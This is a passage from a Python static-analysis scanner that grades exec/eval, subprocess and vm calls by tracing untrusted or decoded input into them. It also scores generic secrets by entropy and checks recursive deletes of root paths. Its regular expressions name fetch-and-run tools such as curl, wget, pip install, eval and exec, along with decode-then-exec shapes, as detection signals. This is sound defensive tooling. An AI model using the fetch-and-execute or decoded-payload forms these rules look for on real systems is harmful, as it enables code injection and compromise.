    live service (``_KEY_USED_LIVE_RE``). Mutates and returns ``findings``."""
    for f in findings:
        pre = getattr(f, "trivial_key_pre", None)
        if pre is None or f.severity != "low" or f.remediation != WHY_TRIVIAL_KEY:
            continue
        own = getattr(f, "file_path", "") or ""
        refs = [r for r in (pre[3], Path(own).name if own else "") if r]
        refs += [Path(own).stem] if own and Path(own).suffix.lower() in (
            ".pem", ".key", ".der", ".p8", ".crt") else []
        for p, t in texts.items():
            if (not t or p == own or Path(p).suffix.lower() not in _KEY_USER_EXTS
                    or not _KEY_USED_LIVE_RE.search(t)):
                continue
            if any(re.search(r"(?<![\w$])" + re.escape(r) + r"(?![\w$])", t) for r in refs):
                f.severity, f.payload, f.name = pre[0], pre[1], pre[2]
                f.remediation = ""
                break
    return findings


def _generic_secret_plausible(value: str) -> bool:
    """A generic ``token = "…"`` value counts only if it LOOKS like a credential: letters
    AND digits, Shannon entropy >= 3.5 bits/char, no ``/`` (path- or label-shaped
    constants such as ``"auth-request-type/at"``). Provider rules are untouched."""
    import math

    if "/" in value:
        return False
    if not (re.search(r"[A-Za-z]", value) and re.search(r"\d", value)):
        return False
    counts: dict[str, int] = {}
    for ch in value:
        counts[ch] = counts.get(ch, 0) + 1
    n = len(value)
    entropy = -sum((c / n) * math.log2(c / n) for c in counts.values())
    return entropy >= 3.5


_SHARED_KEY_NAME_RE = re.compile(
    r"(?i)(?:default|public|demo|shared|sample|example|dummy|fake|placeholder|community)")


def _assigned_identifier(line: str, key_pos: int) -> str:
    """The whole identifier the generic-key rule matched inside: `defaultApiKey` for a
    match that starts at `ApiKey`, `DEMO_TOKEN` for one that starts at `TOKEN`."""
    head = re.search(r"[\w$]*$", line[:key_pos])
    tail = re.match(r"[\w$]*", line[key_pos:])
    return (head.group(0) if head else "") + (tail.group(0) if tail else "")


_JS_ASSIGN_RE_CACHE: dict[str, re.Pattern] = {}


def _resolve_js_assignment(lines: list[str], idx: int, name: str) -> str | None:
    """The expression last assigned to JS ``name`` in the ~80 lines above ``idx``
    (``const C = 'cu' + 'rl …'``, ``let a = 'x', b = 'y'``), as source text. A compound
    assignment (``C += …``) makes the value unknown: ``None``. Used only to RAISE an
    exec verdict (see ``classify_js_exec``)."""
    from src.scanner.exec_classify import split_top_level_args

    rx = _JS_ASSIGN_RE_CACHE.get(name)
    if rx is None:
        rx = re.compile(r"(?<![\w$.])" + re.escape(name) + r"\s*([-+*/%|&^]?)=(?![=>])")
        _JS_ASSIGN_RE_CACHE[name] = rx
    for n in range(idx - 1, max(-1, idx - 80), -1):
        m = rx.search(lines[n])
        if not m:
            continue
        if m.group(1):
            return None
        rest = lines[n][m.end():].strip()
        # `const script =` with the value on the following line(s), or a `+` chain that
        # continues: read on until the statement ends (rollup's dist/native.js).
        k = n + 1
        while k < min(len(lines), n + 8) and k < idx and (
                not rest or rest.endswith(("+", "=", "(", ",")) and not rest.endswith(";")):
            nxt = lines[k].strip()
            if not nxt or nxt.startswith("//"):
                k += 1
                continue
            rest = f"{rest} {nxt}".strip()
            k += 1
            if rest.endswith(";"):
                break
        args = split_top_level_args(rest)
        rhs = (args[0] if args else "").rstrip().rstrip(";").strip()
        return rhs or None
    return None


def _text_decode_flows(lines: list[str], idx: int, call_src: str) -> bool:
    """Does percent-decoding / ``unescape`` / a reversed string / evaluated code build
    this exec call, inline or through a name assigned from one (80 lines above)?"""
    from src.scanner.exec_classify import TEXT_DECODE_RE

    if TEXT_DECODE_RE.search(call_src):
        return True
    tainted = _tainted_names(lines, idx - 80, idx + 1,
                             lambda _n, ln: bool(TEXT_DECODE_RE.search(ln)))
    return any(_uses_name(call_src, t) for t in tainted)


def _resolve_py_assignment(lines: list[str], idx: int, name: str):
    """Find ``name = <expr>`` in the preceding ~80 lines and return the parsed RHS
    (``ast`` node) — so ``cmd = ["git", "log"]`` …  ``Popen(cmd)`` reads as fixed argv."""
    from src.scanner.exec_classify import _parse_expr, extract_call

    rx = _PY_ASSIGN_RE_CACHE.get(name)
    if rx is None:
        rx = re.compile(r"^\s*" + re.escape(name) + r"\s*(?::[^=\n]+)?=(?!=)\s*(.*)$")
        _PY_ASSIGN_RE_CACHE[name] = rx
    loop_rx = _PY_ASSIGN_RE_CACHE.get("for " + name)
    if loop_rx is None:
        # `for cmd in ["npx.cmd", "npx.exe", "npx"]:` binds `cmd` to each element; the
        # list node is returned and read as "one of these constants".
        loop_rx = re.compile(r"^\s*(?:async\s+)?for\s+" + re.escape(name)
                             + r"\s+in\s+([\[(].*[\])])\s*:\s*(?:#.*)?$")
        _PY_ASSIGN_RE_CACHE["for " + name] = loop_rx
    for n in range(idx - 1, max(-1, idx - 80), -1):
        lm = loop_rx.match(lines[n])
        if lm:
            return _parse_expr(lm.group(1))
        m = rx.match(lines[n])
        if not m:
            continue
        rhs = m.group(1).strip()
        if rhs[:1] in "[(":
            col = len(lines[n]) - len(m.group(1))
            got = extract_call(lines, n, col, lang="python", max_lines=30)
            if got:
                return _parse_expr(got[0])
            return None
        return _parse_expr(rhs.split("#", 1)[0])
    return None


def _why(label: str, category: str, kind: str) -> str:
    """Remediation text for a classified finding: a capability carries only its
    one-line description; a defect carries the reason plus the category hint."""
    if not label:
        return ""
    label = label[0].upper() + label[1:]
    if kind == "capability":
        return label
    hint = _REMEDIATION_HINTS.get(category, "Review and address this finding")
    return f"{label} — {hint}"


# Co-occurrence composites measure "nearby" in LINES — meaningless in a bundled
# file with 19 KB lines, where everything is within one line of everything. Cap the
# character distance too (≈ the same 40 lines of ordinary code).
_COOCCUR_MAX_CHARS = 4000


def _cooccur(
    lines: list[str], prose: set[int], re_a: re.Pattern, re_b: re.Pattern,
    max_lines: int, exclude_b: re.Pattern | None = None,
) -> int | None:
    """Earliest 0-based line where an ``re_a`` hit and an ``re_b`` hit sit within
    ``max_lines`` lines AND ``_COOCCUR_MAX_CHARS`` characters of each other (prose
    lines excluded); None when they don't."""
    offsets: list[int] = []
    pos = 0
    for ln in lines:
        offsets.append(pos)
        pos += len(ln) + 1
    a_hits = [(i, offsets[i] + m.start()) for i, ln in enumerate(lines)
              if i not in prose for m in [re_a.search(ln)] if m]
    if not a_hits:
        return None
    b_hits = [(i, offsets[i] + m.start()) for i, ln in enumerate(lines)
              if i not in prose and not (exclude_b and exclude_b.search(ln))
              for m in [re_b.search(ln)] if m]
    best: int | None = None
    for ai, ap in a_hits:
        for bi, bp in b_hits:
            if abs(ai - bi) <= max_lines and abs(ap - bp) <= _COOCCUR_MAX_CHARS:
                cand = min(ai, bi)
                best = cand if best is None else min(best, cand)
    return best


def _cooccur_flow(
    lines: list[str], prose: set[int], is_src, re_b: re.Pattern, max_lines: int,
    exclude_b: re.Pattern | None = None,
) -> int | None:
    """Like :func:`_cooccur`, but the ``re_b`` sink must USE the source: the source
    expression inline on the sink's line after the sink, or a name tainted from a
    source line (assigned from it, directly or through other names). Earliest 0-based
    line of a qualifying pair within ``max_lines`` / ``_COOCCUR_MAX_CHARS``."""
    offsets: list[int] = []
    pos = 0
    for ln in lines:
        offsets.append(pos)
        pos += len(ln) + 1
    src_lines = [i for i, ln in enumerate(lines) if i not in prose and is_src(ln)]
    if not src_lines:
        return None
    src_set = set(src_lines)
    tainted = _tainted_names(lines, 0, len(lines), lambda n, _ln: n in src_set)
    best: int | None = None
    for bi, ln in enumerate(lines):
        if bi in prose or (exclude_b and exclude_b.search(ln)):
            continue
        m = re_b.search(ln)
        if not m:
            continue
        sink_tail = ln[m.start():] + "\n" + (lines[bi + 1] if bi + 1 < len(lines) else "")
        uses = is_src(ln[m.start():]) or any(_uses_name(sink_tail, t) for t in tainted)
        if not uses:
            continue
        bp = offsets[bi] + m.start()
        for ai in src_lines:
            if abs(ai - bi) <= max_lines and abs(offsets[ai] - bp) <= _COOCCUR_MAX_CHARS:
                cand = min(ai, bi)
                best = cand if best is None else min(best, cand)
    return best


_LOADER_CTX_RE = re.compile(
    r"fetch\s*\(|urlopen|urlretrieve|requests\.|httpx\.|axios|https?\.get|\bcurl\b|\bwget\b|"
    r"pip\s+install|npm\s+install|\bimport\b|\brequire\s*\(|download|\bexec\s*\(|"
    r"\beval\s*\(|\bsource\b|<script|\bopen\s*\(",
    re.IGNORECASE,
)
_LOADER_CTX_CHARS = 300


def _has_loader_context(lines: list[str], idx: int, pos: int) -> bool:
    """A load/fetch/exec token within ~300 characters of ``lines[idx][pos]`` (spanning
    up to 2 neighbouring lines) — bounded by characters so a bundled 10 KB line can't
    supply the context from unrelated code."""
    window = lines[idx][max(0, pos - _LOADER_CTX_CHARS): pos + _LOADER_CTX_CHARS]
    before = "\n".join(lines[max(0, idx - 2): idx])[-_LOADER_CTX_CHARS:]
    after = "\n".join(lines[idx + 1: idx + 3])[:_LOADER_CTX_CHARS]
    return bool(_LOADER_CTX_RE.search(before + "\n" + window + "\n" + after))
_UNTRUSTED_DEF_RE = re.compile(
    # a DEFINITION named fetch/webhook (`async fetch(path) {`, `def fetch(self`) is
    # not an ingestion point
    r"(?:\basync\s+|\bfunction\s+|\bdef\s+|^\s*)(?:fetch|webhook)\s*\([^)]*\)\s*(?:\{|:|->)",
)


def _untrusted_lines(lines: list[str], candidates=None) -> list[int]:
    """``candidates``: the line indices UNTRUSTED_INPUT_RE can match on (from
    ``LineFilter.lines``); None tries every line."""
    # A comment that mentions a webhook / fetch is not an ingestion point (next.js
    # run-tests.js: "parsed by the commenter webhook", precision PR 2).
    idxs = range(len(lines)) if candidates is None else sorted(candidates)
    return [i for i in idxs
            if UNTRUSTED_INPUT_RE.search(lines[i]) and not _UNTRUSTED_DEF_RE.search(lines[i])
            and not lines[i].lstrip().startswith(("#", "//", "*", "/*"))]


def _near(idxs: list[int], idx: int, window: int) -> bool:
    return any(abs(i - idx) <= window for i in idxs)


# --- Flow, not proximity (precision PR 2) ------------------------------------------
# A tiny line-level taint pass: a name is tainted when it is assigned (or bound by
# `with … as x` / an arrow-callback parameter) on a line that reads a source, or from an
# expression that uses an already-tainted name. Regex-level, language-agnostic
# (Python / JS / TS); it errs toward "flows" only through explicit assignments.
_TAINT_ASSIGN_RE = re.compile(
    r"^\s*(?:export\s+)?(?:(?:const|let|var)\s+)?"
    r"(?P<lhs>[A-Za-z_$][\w$]*(?:\.[A-Za-z_$][\w$]*)*(?:\s*,\s*[A-Za-z_$][\w$]*)*"
    r"|\{[^}]*\}|\[[^\]]*\]|\([^)]*\))"
    r"\s*(?::\s*[^=]+?)?=(?![=>])\s*(?P<rhs>.*)$",
)
_TAINT_AS_RE = re.compile(r"\bas\s+([A-Za-z_]\w*)\s*:")
_TAINT_ARROW_RE = re.compile(
    r"(?:\(\s*([^()]*?)\s*\)|\b([A-Za-z_$][\w$]*))\s*=>|"
    r"\bfunction\s*[\w$]*\s*\(\s*([^()]*?)\s*\)",
)
_TAINT_SKIP_NAMES = frozenset({
    "const", "let", "var", "await", "async", "function", "return", "new", "this", "self",
    "true", "false", "null", "None", "undefined",
})


def _names_in(text: str) -> set[str]:
    return {n for n in re.findall(r"[A-Za-z_$][\w$]*", text) if n not in _TAINT_SKIP_NAMES}


def _uses_name(text: str, name: str) -> bool:
    if name not in text:  # the regex below needs the name verbatim
        return False
    return bool(re.search(r"(?<![\w$.])" + re.escape(name) + r"(?![\w$])", text))


def _tainted_names(lines: list[str], start: int, end: int, is_source) -> set[str]:
    """Names tainted by a source between ``lines[start:end]`` (in order, two passes so
    a module-level parse below a function still counts for whole-file windows)."""
    tainted: set[str] = set()
    for _pass in range(2):
        before = len(tainted)
        for n in range(max(0, start), min(end, len(lines))):
            ln = lines[n]
            src_here = is_source(n, ln)
            m = _TAINT_ASSIGN_RE.match(ln)
            if m:
                rhs = m.group("rhs")
                if src_here or any(_uses_name(rhs, t) for t in tainted):
                    lhs = m.group("lhs")
                    tainted |= {lhs} if "." in lhs and "," not in lhs else _names_in(lhs)
            if src_here:
                am = _TAINT_AS_RE.search(ln)
                if am:
                    tainted.add(am.group(1))
                for pm in _TAINT_ARROW_RE.finditer(ln):
                    tainted |= _names_in(next(g for g in pm.groups() if g is not None)
                                         if any(pm.groups()) else "")
        if len(tainted) == before:
            break
    return tainted


def _untrusted_flows(lines: list[str], idx: int, call_src: str, untrusted: list[int]) -> bool:
    """Does an untrusted value (request body / query / fetched content) REACH the call?
    Direct inline use in the call, or a name assigned from such a value within the
    ``_UNTRUSTED_WINDOW`` lines above. An unrelated ``fetch(`` nearby is not a flow."""
    if UNTRUSTED_INPUT_RE.search(call_src):
        return True
    src = set(untrusted)
    tainted = _tainted_names(lines, idx - _UNTRUSTED_WINDOW, idx + 1,
                             lambda n, _ln: n in src)
    return any(_uses_name(call_src, t) for t in tainted)


# `'.'.join(ids[::-1])` reverses a LIST of names (IPython's completer); it is not the
# reversed-string decode that `[::-1]` in DECODE_SINK_RE is for.
_JOIN_REVERSED_LIST_RE = re.compile(r"""['"][^'"]+['"]\s*\.\s*join\s*\([^)]*\[::-1\]""")


def _is_decode_line(line: str) -> bool:
    from src.scanner.exec_classify import ASSEMBLY_DECODE_RE

    if ASSEMBLY_DECODE_RE.search(line):
        return True  # chr()/bytes([...])/fromCharCode assembly hides text like a decode
    return bool(DECODE_SINK_RE.search(line)) and not (
        _JOIN_REVERSED_LIST_RE.search(line)
        and not DECODE_SINK_RE.search(_JOIN_REVERSED_LIST_RE.sub(" ", line)))


def _decoded_flows(lines: list[str], idx: int, call_src: str) -> bool:
    """Does a DECODED value (base64 / hex / zlib / reversed string) build this call?
    Inline in the call, or through a name assigned from a decode within 80 lines above.
    A decoded payload handed to a shell keeps the shell finding high (precision PR 2)."""
    if _is_decode_line(call_src):
        return True
    tainted = _tainted_names(lines, idx - 80, idx + 1,
                             lambda _n, ln: _is_decode_line(ln))
    return any(_uses_name(call_src, t) for t in tainted)


_EVAL_METHOD_CALL_RE = re.compile(r"\.(?:eval|exec|runsource|runcode|run_code)\s*\(")
_PY_CALL_RE = re.compile(r"(?<![\w.])(?:self\.|cls\.)?([A-Za-z_]\w*)\s*\(")


def _untrusted_to_eval_method(lines: list[str], untrusted: list[int],
                              prose: set[int]) -> int | None:
    """0-based line of the first ``.eval(`` / ``.exec(`` / ``.runsource(`` method call
    whose argument carries untrusted input: inline, through a name assigned from it, or
    through the parameter of a function in this file that such a name is passed to (one
    hop). ``None`` when there is no such flow."""
    from src.scanner.exec_classify import extract_call, split_top_level_args

    src = set(untrusted)
    tainted = _tainted_names(lines, 0, len(lines), lambda n, _ln: n in src)
    if not tainted and not any(_EVAL_METHOD_CALL_RE.search(lines[i]) for i in untrusted):
        return None
    # One hop: `self.execute_command(request, cmd, frame)` taints the matching parameter
    # of `def execute_command(self, request, command, frame)`.
    defs: dict[str, list[str]] = {}
    for i, ln in enumerate(lines):
        m = re.match(r"\s*(?:async\s+)?def\s+([A-Za-z_]\w*)\s*\(", ln)
        if m:
            sig = " ".join(lines[i: i + 8])
            got = extract_call([sig], 0, 0, lang="python", max_lines=1)
            inner = got[0][got[0].find("(") + 1: -1] if got else ""
            params = [re.split(r"[:=]", p)[0].strip().lstrip("*")
                      for p in split_top_level_args(inner)]
            defs[m.group(1)] = [p for p in params if p and p not in ("self", "cls", "/", "")]
    hop: set[str] = set()
    for i, ln in enumerate(lines):
        if i in prose or not tainted:
            continue
        for m in _PY_CALL_RE.finditer(ln):
            params = defs.get(m.group(1))
            if not params:
                continue
            got = extract_call(lines, i, m.start(1), lang="python", max_lines=6)
            if not got:
                continue
            call = got[0]
            args = split_top_level_args(call[call.find("(") + 1: -1])
            for k, a in enumerate(args):
                if "=" in a.split("(")[0] or k >= len(params):
                    continue
                if any(_uses_name(a, t) for t in tainted):
                    hop.add(params[k])
    reach = tainted | hop
    for i, ln in enumerate(lines):
        if i in prose:
            continue
        m = _EVAL_METHOD_CALL_RE.search(ln)
        if not m:
            continue
        got = extract_call(lines, i, m.start() + 1, lang="python", max_lines=6)
        arg = got[0] if got else ln[m.start():]
        if UNTRUSTED_INPUT_RE.search(arg) or any(_uses_name(arg, t) for t in reach):
            return i
    return None


# JS: the program's OWN command line / environment.
_JS_CLI_SOURCE_RE = re.compile(
    r"process\.argv|process\.env|\bminimist\s*\(|\byargs\b|\.opts\s*\(\s*\)|"
    r"\bparseArgs\s*\(|\bmeow\s*\(|\bcac\s*\(|\bprogram\.args\b",
)
_JS_CLI_FILE_RE = re.compile(
    r"process\.argv|process\.env|['\"](?:minimist|yargs(?:/[\w/]+)?|commander|meow|cac|"
    r"node:util)['\"]",
)
_JS_ACTION_RE = re.compile(r"\.action\s*\(\s*(?:async\s+)?(?:function\s*[\w$]*\s*)?"
                           r"\(?\s*([^()=]*?)\s*\)?\s*(?:=>|\{)")
# Pure helpers / globals that may wrap a CLI value without making it something else.
_JS_CLI_NEUTRAL = frozenset({
    "path", "JSON", "String", "Number", "Math", "Object", "Array", "encodeURIComponent",
    "quote", "shellQuote", "shellEscape", "escape", "join", "dirname", "resolve",
    "basename", "relative", "normalize", "slice", "trim", "toString", "process", "argv",
    "env", "cwd",
})


def _js_cli_expr_checker(content: str, lines: list[str]):
    """``is_cli_expr(expr)`` for a JS file that reads its own CLI / environment, else
    ``None``. An expression counts when it reads ``process.argv`` / ``process.env`` /
    a minimist / yargs / commander result directly, or every identifier it roots in is
    a name bound to one (whole file: options are parsed once, used far below)."""
    if not _JS_CLI_FILE_RE.search(content):
        return None
    names = _tainted_names(lines, 0, len(lines),
                           lambda _n, ln: bool(_JS_CLI_SOURCE_RE.search(ln)))
    for m in _JS_ACTION_RE.finditer(content):  # commander `.action((dir, opts) => …)`
        names |= _names_in(m.group(1))

    def is_cli_expr(expr: str) -> bool:
        if _JS_CLI_SOURCE_RE.search(expr) and not UNTRUSTED_INPUT_RE.search(expr):
            return True
        stripped = re.sub(r"(['\"`])(?:\\.|(?!\1).)*\1", " ", expr)
        roots = set(re.findall(r"(?<![\w$.])([A-Za-z_$][\w$]*)", stripped))
        roots -= _TAINT_SKIP_NAMES
        if not roots:
            return False
        return all(r in names or r in _JS_CLI_NEUTRAL for r in roots) and \
            any(r in names for r in roots)
    return is_cli_expr


_CLI_IMPORT_RE = re.compile(r"^\s*(?:import|from)\s+(?:typer|click|argparse)\b", re.MULTILINE)
_CLI_DECORATOR_RE = re.compile(
    r"^\s*@(?:(?:click|typer)\.|[\w.]+\.(?:command|callback|group)\s*(?:\(|$))",
)
_CLI_ARGS_RE = re.compile(r"\bsys\.argv\b|\.parse_(?:known_)?args\s*\(")


def _cli_origin(lines: list[str], idx: int, has_cli_import: bool) -> bool:
    """Is the call at ``lines[idx]`` inside the program's OWN command-line entry point —
    a typer/click command (decorated function, file imports typer/click) or an
    argparse / ``sys.argv`` main? Arguments there come from the person running the CLI,
    not from a remote party (precision PR 2 calibration). A bot framework's
    ``@bot.command`` does not count: the file must import typer, click or argparse."""
    if not has_cli_import or idx >= len(lines):
        return False
    cur = len(lines[idx]) - len(lines[idx].lstrip())
    for n in range(idx - 1, max(-1, idx - 600), -1):
        st = lines[n].lstrip()
        # Blank, comment, and closing-bracket lines (the `) -> None:` that ends a
        # multi-line signature) say nothing about the enclosing block.
        if not st or st.startswith(("#", ")", "]", "}")):
            continue
        ind = len(lines[n]) - len(st)
        if ind >= cur:
            continue
        cur = ind
        if st.startswith(("def ", "async def ")):
            for k in range(n - 1, max(-1, n - 15), -1):
                dst = lines[k].lstrip()
                dind = len(lines[k]) - len(dst)
                if dind == ind and not dst.startswith(("@", ")")):
                    break
                if _CLI_DECORATOR_RE.match(lines[k]):
                    return True
            return any(_CLI_ARGS_RE.search(ln) for ln in lines[n: idx + 1])
        if st.startswith("if __name__"):
            return any(_CLI_ARGS_RE.search(ln) for ln in lines)
        if ind == 0 and not st.startswith(("class ", "try", "with ", "for ", "if ", "else",
                                            "elif ", "except", "finally")):
            return False
    return False


# Decorators that make a function's PARAMETERS come from a remote party: a web route, a
# chat-bot command, an agent / MCP tool, an event handler. (A click / typer command is
# the program's own CLI, see `_cli_origin`; this rule never applies in such a file.)
_REMOTE_HANDLER_DECORATOR_RE = re.compile(
    r"^\s*@(?:[\w.]+\.)?(?:route|get|post|put|patch|delete|websocket|command|tool|call_tool|"
    r"event|listen|listener|message_handler|on_message|handler|task|slash_command|"
    r"hybrid_command|app_command)\b"
    r"|^\s*@(?:tool|mcp_tool|function_tool)\b",
)
_PY_PARAM_RE = re.compile(r"(?:^|,|\()\s*\*{0,2}([A-Za-z_]\w*)\s*(?=[:=,)])")


def _remote_handler_params(lines: list[str], idx: int, has_cli_import: bool) -> set[str]:
    """Parameters of the function enclosing ``lines[idx]`` when it is a remote-entry
    handler (see above), else empty. Precision PR 2: with the shell ladder, such a
    parameter reaching a command is "untrusted input in reach" (high)."""
    if has_cli_import or idx >= len(lines):
        return set()
    cur = len(lines[idx]) - len(lines[idx].lstrip())
    for n in range(idx - 1, max(-1, idx - 400), -1):
        st = lines[n].lstrip()
        if not st or st.startswith(("#", ")", "]", "}")):
            continue
        ind = len(lines[n]) - len(st)
        if ind >= cur:
            continue
        cur = ind
        if not st.startswith(("def ", "async def ")):
            if ind == 0:
                return set()
            continue
        decorated = False
        for k in range(n - 1, max(-1, n - 15), -1):
            dst = lines[k].lstrip()
            if not dst.startswith("@") and not dst.startswith(")"):
                if dst and len(lines[k]) - len(dst) <= ind:
                    break
                continue
            if _REMOTE_HANDLER_DECORATOR_RE.match(lines[k]):
                decorated = True
                break
        if not decorated:
            return set()
        sig = " ".join(lines[n: min(len(lines), n + 10)])
        open_i = sig.find("(")
        close_i = sig.find(")", open_i)
        params = {m.group(1) for m in _PY_PARAM_RE.finditer(sig[open_i: close_i + 1])}
        return params - {"self", "cls", "ctx", "context", "interaction", "request", "req"}
    return set()


def _in_py_string_literal(line: str, pos: int) -> bool:
    """Is ``line[pos]`` inside a single-line ``'…'`` / ``"…"`` literal? (A matched
    ``shell=True`` inside an error message is text, not a keyword argument.)"""
    q: str | None = None
    i = 0
    while i < pos:
        ch = line[i]
        if q is not None:
            if ch == "\\":
                i += 2
                continue
            if ch == q:
                q = None
        elif ch == "#":
            return True  # trailing comment
        elif ch in "'\"":
            q = ch
        i += 1
    return q is not None


# A method / function name at a statement or member boundary: the line start, or (in
# minified code, where a class body is one line) right after `}` `;` `,` `{`
# (`...query(n,i)}async exec(t,r){`, @electric-sql/pglite 2026-11-10). `name(args) {`
# there is never a call: a call cannot be followed by a block on the same line.
_JS_DEF_MODS = r"\s*(?:(?:async|static|public|private|protected|export|override)\s+)*\*?\s*$"
_JS_METHOD_DEF_PREFIX_RE = re.compile(r"^" + _JS_DEF_MODS)
_JS_MINIFIED_DEF_PREFIX_RE = re.compile(r"[{};,]" + _JS_DEF_MODS)
_JS_METHOD_DEF_RE = re.compile(
    r"[\w$]+\s*\([^()]*\)\s*(?::\s*[\w$<>\[\]|,. ]+)?\s*\{")


def _js_call_is_text_or_def(line: str, pos: int, start_in: str | None = None) -> bool:
    """Is the exec-family name at ``line[pos]`` NOT a call: inside a string literal or a
    comment on this line, or the name of a definition (`function execSync(cmd) {`, a
    class method `exec(cmd, opts) {`)? ``start_in`` seeds the state for a line that
    begins inside a template literal opened earlier. Precision PR 2."""
    in_str: str | None = start_in
    escape = False
    i = 0
    while i < pos:
        ch = line[i]
        if in_str is not None:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == in_str:
                in_str = None
            elif in_str == "`" and line.startswith("${", i):
                return False  # code inside a template expression
            i += 1
            continue
        if line.startswith("//", i):
            return True
        if line.startswith("/*", i):
            end = line.find("*/", i + 2)
            if end == -1 or end >= pos:
                return True
            i = end + 2
            continue
        if ch in "'\"`":
            in_str = ch
        i += 1
    if in_str is not None:
        return True
    head = line[:pos]
    if re.search(r"\bfunction\s*\*?\s*$", head):
        return True
    return bool((_JS_METHOD_DEF_PREFIX_RE.match(head)
                 or _JS_MINIFIED_DEF_PREFIX_RE.search(head[-96:]))
                and _JS_METHOD_DEF_RE.match(line, pos))


def _classify_exec_match(
    lines: list[str], idx: int, match: re.Match, file_lang: str | None,
    untrusted: list[int], has_cli_import: bool = False, js_cli=None,
    func: str | None = None,
):
    """Run the exec classifier for a matched subprocess/os.system/child_process call.
    ``func``: the function an aliased call stands for (``run`` bound to ``execSync``,
    ``src/scanner/exec_alias.py``); by default the matched name."""
    from src.scanner.exec_classify import (
        classify_js_exec,
        classify_python_exec,
        extract_call,
    )

    near = _near(untrusted, idx, _UNTRUSTED_WINDOW)
    lang = "python" if file_lang == "python" else "js"
    # JS: start at the function name, so `require('child_process').spawn(...)` yields
    # spawn's argument list, not require's.
    start = match.start() if lang == "python" else match.start(1)
    got = extract_call(lines, idx, start, lang=lang)
    call_src, consumed = (got if got else (lines[idx][start:], 1))
    flow = near and _untrusted_flows(lines, idx, call_src, untrusted)
    payload = _decoded_flows(lines, idx, call_src) or _text_decode_flows(lines, idx, call_src)
    if lang == "python" and not near:
        # A remote handler's own parameter (web route, chat-bot command, agent tool)
        # reaching the call is untrusted input in reach (precision PR 2).
        params = _remote_handler_params(lines, idx, has_cli_import)
        near = any(_uses_name(call_src, p) for p in params)
    if lang == "python":
        func = func or next(g for g in match.groups() if g)
        return classify_python_exec(
            call_src, func, untrusted_near=near, consumed=consumed,
            resolve_name=lambda nm: _resolve_py_assignment(lines, idx, nm),
            cli_origin=_cli_origin(lines, idx, has_cli_import), untrusted_flow=flow,
            payload_flow=payload,
        )
    return classify_js_exec(call_src, func or match.group(1), untrusted_near=near,
                            consumed=consumed,
                            untrusted_flow=flow, is_cli_expr=js_cli, payload_flow=payload,
                            resolve_name=lambda nm: _resolve_js_assignment(lines, idx, nm))


def _classify_eval_match(lines: list[str], idx: int, match: re.Match, untrusted: list[int]):
    """eval()/exec() (Python): constant → capability; decoded payload → defect high;
    variable → capability unless untrusted input is nearby (then the original high)."""
    import ast as _ast

    from src.scanner.exec_classify import (
        CAP_EVAL,
        ExecVerdict,
        _const_str,
        _parse_expr,
        extract_call,
        inline_code_is_payload,
    )

    got = extract_call(lines, idx, match.start(), lang="python")
    call_src, consumed = (got if got else (lines[idx][match.start():], 1))
    near = _near(untrusted, idx, _UNTRUSTED_WINDOW)
    if DECODE_SINK_RE.search(call_src):
        # The one-line decoded-payload shape is the OBFUSCATION rule's finding
        # ("Decoded payload fed to exec/eval"); don't report the same line twice.
        if _DECODED_EXEC_LINE_RE.search(lines[idx]):
            return None
        return ExecVerdict("defect", "high", "exec/eval of a decoded payload", "", consumed,
                           payload=True)
    node = _parse_expr(call_src)
    if isinstance(node, _ast.Call) and node.args:
        s = _const_str(node.args[0])
        if s is not None:
            # Precision PR 2: a constant whose only "danger" is that it execs/evals a
            # NAME is a compatibility shim (six's `exec_`, future's `exec_`, py's
            # `exec_=exec`): `exec("exec _code_ in _globs_, _locs_")` runs whatever the
            # caller passes, exactly like `exec(code)`. Judge it as dynamic evaluation.
            # A constant that decodes / fetches / imports / spawns stays high.
            if INLINE_CODE_DANGER_RE.search(_SHIM_EXEC_WORD_RE.sub(" ", s)):
                return ExecVerdict("defect", "high",
                                   "constant code string that execs/decodes/fetches", "",
                                   consumed, payload=inline_code_is_payload(s))
            if not _SHIM_EXEC_WORD_RE.search(s):
                return ExecVerdict("capability", "info", "evaluates a constant code string",
                                   CAP_EVAL, consumed)
    if near:
        # Flow, not proximity (precision PR 2): high only when the untrusted value
        # reaches the evaluated expression; an unrelated fetch in the same file is a
        # medium.
        if _untrusted_flows(lines, idx, call_src, untrusted):
            return ExecVerdict("defect", "high", "dynamic code evaluation of untrusted input",
                               "", consumed, payload=True)
        return ExecVerdict("defect", "medium", "dynamic code evaluation in a file that reads "
                           "untrusted input (no flow to the call found)", "", consumed)
    return ExecVerdict("capability", "low",
                       "evaluates code built at runtime (no untrusted input in reach)",
                       CAP_EVAL, consumed)


# The exec/eval/compile words a compatibility shim's constant code may contain.
_SHIM_EXEC_WORD_RE = re.compile(r"\b(?:exec|eval|compile)\b")


def _classify_vm_match(lines: list[str], idx: int, match: re.Match,
                       untrusted: list[int]) -> tuple[str, str, str]:
    """``(kind, severity, label)`` for a Node ``vm.runInContext`` /
    ``runInNewContext`` / ``compileFunction`` call: the eval rule's ladder."""
    from src.scanner.exec_classify import (
        _js_literal,
        extract_call,
        split_top_level_args,
    )

    got = extract_call(lines, idx, match.start(), lang="js")
    call_src = got[0] if got else lines[idx][match.start():]
    open_i, close_i = call_src.find("("), call_src.rfind(")")
    inner = call_src[open_i + 1: close_i] if 0 <= open_i < close_i else ""
    args = split_top_level_args(inner)
    first = args[0] if args else ""
    if _js_literal(first) is not None:
        if INLINE_CODE_DANGER_RE.search(_js_literal(first) or ""):
            return "defect", "high", "runs a constant script that execs/decodes/fetches"
        return "capability", "info", "runs a constant script in a VM context"
    if _is_decode_line(first) or _decoded_flows(lines, idx, call_src):
        return "defect", "high", "runs a decoded payload in a VM context"
    if _near(untrusted, idx, _UNTRUSTED_WINDOW):
        if _untrusted_flows(lines, idx, call_src, untrusted):
            return "defect", "high", "runs untrusted input as code in a VM context"
        return ("defect", "medium", "runs code in a VM context in a file that reads untrusted "
                "input (no flow to the call found)")
    return "capability", "low", "runs code built at runtime in a VM context (no untrusted " \
        "input in reach)"


def _rmtree_is_dangerous(lines: list[str], idx: int, match: re.Match) -> bool:
    """A recursive delete is a defect only when its first argument is a literal root /
    home path; `rmtree(build_dir)` is a capability."""
    from src.scanner.exec_classify import extract_call, split_top_level_args

    got = extract_call(lines, idx, match.start(), lang="python")
    call_src = got[0] if got else lines[idx][match.start():]
    open_i, close_i = call_src.find("("), call_src.rfind(")")
    inner = call_src[open_i + 1: close_i] if 0 <= open_i < close_i else call_src[open_i + 1:]
    args = split_top_level_args(inner)
    if not args:
        return False
    first = args[0].strip().strip("\"'`")
